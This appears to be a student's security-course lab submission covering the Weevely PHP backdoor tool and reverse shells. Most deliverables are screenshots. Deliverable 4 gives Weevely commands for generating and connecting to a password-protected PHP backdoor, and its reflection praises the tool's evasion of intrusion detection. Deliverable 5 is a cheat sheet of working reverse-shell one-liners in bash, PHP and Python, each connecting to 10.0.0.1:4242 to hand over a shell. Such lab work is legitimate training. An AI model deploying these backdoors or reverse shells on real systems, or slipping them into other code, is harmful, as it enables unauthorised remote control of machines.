# Class Activity 8.1 - Weevely

### Deliverable 1
![image](https://github.com/user-attachments/assets/88d9b714-184f-4eee-9ad4-a9c9844c5d96)

### Deliverable 2
![image](https://github.com/user-attachments/assets/ba604226-b742-4f7e-9fe2-30c29f8321a0)

### Deliverable 3
![image](https://github.com/user-attachments/assets/d3076ad8-88c5-426a-9405-8fe05b160ed8)

### Deliverable 4
**Weevely Usage**

```weevely generate <password> <directory>```

```weevely http://10.0.5.25/<filename>.php <password>```

**Reflection**
<p>
Weevely is a tool that allows you to create a php backdoor but uses a password to encrypt the communication via the reverse php shell. This is advantageous because when you perform an action like cat /etc/passwd it's encrypted so IDS systems can't detect that action being taken.
</p>

### Class Activity 8.2 - Reverse Shells

### Deliverable 1
![image](https://github.com/user-attachments/assets/33cccfb6-6241-4f68-b158-7c79e94a6303)

### Deliverable 2
![image](https://github.com/user-attachments/assets/1a02e264-f7f4-4734-bd3c-2cbf94643941)
![image](https://github.com/user-attachments/assets/cdf05fae-8b5c-4ae0-b120-e55f826efd0c)

### Deliverable 3
![image](https://github.com/user-attachments/assets/cb31a23d-e7b2-4e9e-9e11-30414aa04dcc)
![image](https://github.com/user-attachments/assets/26706d4c-8e66-4ce7-afa5-3a6fb344a5f4)

### Deliverable 4
![image](https://github.com/user-attachments/assets/9d0c3d5d-1640-4e76-bc8d-5fd2ecc4eef7)
![image](https://github.com/user-attachments/assets/03a3e419-3b41-4a57-ae24-7d90d66dc58c)

### Deliverable 5
```
# bash reverse shell
bash -i >& /dev/tcp/10.0.0.1/4242 0>&1

# php reverse shell (PHP has multiple different ways of getting a shell. Exec, shell_exec, /bin/bash, system, passthru, and popen
php -r '$sock=fsockopen("10.0.0.1",4242);exec("/bin/sh -i <&3 >&3 2>&3");'
php -r '$sock=fsockopen("10.0.0.1",4242);shell_exec("/bin/sh -i <&3 >&3 2>&3");'
php -r '$sock=fsockopen("10.0.0.1",4242);`/bin/sh -i <&3 >&3 2>&3`;'
php -r '$sock=fsockopen("10.0.0.1",4242);system("/bin/sh -i <&3 >&3 2>&3");'
php -r '$sock=fsockopen("10.0.0.1",4242);passthru("/bin/sh -i <&3 >&3 2>&3");'
php -r '$sock=fsockopen("10.0.0.1",4242);popen("/bin/sh -i <&3 >&3 2>&3", "r");'

# Python reverse shell. For Linux and Windows hosts the command you run for a python reverse shell is different.
# Windows
python.exe -c "import socket,os,threading,subprocess as sp;p=sp.Popen(['cmd.exe'],stdin=sp.PIPE,stdout=sp.PIPE,stderr=sp.STDOUT);s=socket.socket();s.connect(('10.0.0.1',4242));threading.Thread(target=exec,args=(\"while(True):o=os.read(p.stdout.fileno(),1024);s.send(o)\",globals()),daemon=True).start();threading.Thread(target=exec,args=(\"while(True):i=s.recv(1024);os.write(p.stdin.fileno(),i)\",globals())).start()"

# Linux
export RHOST="10.0.0.1";export RPORT=4242;python -c 'import socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'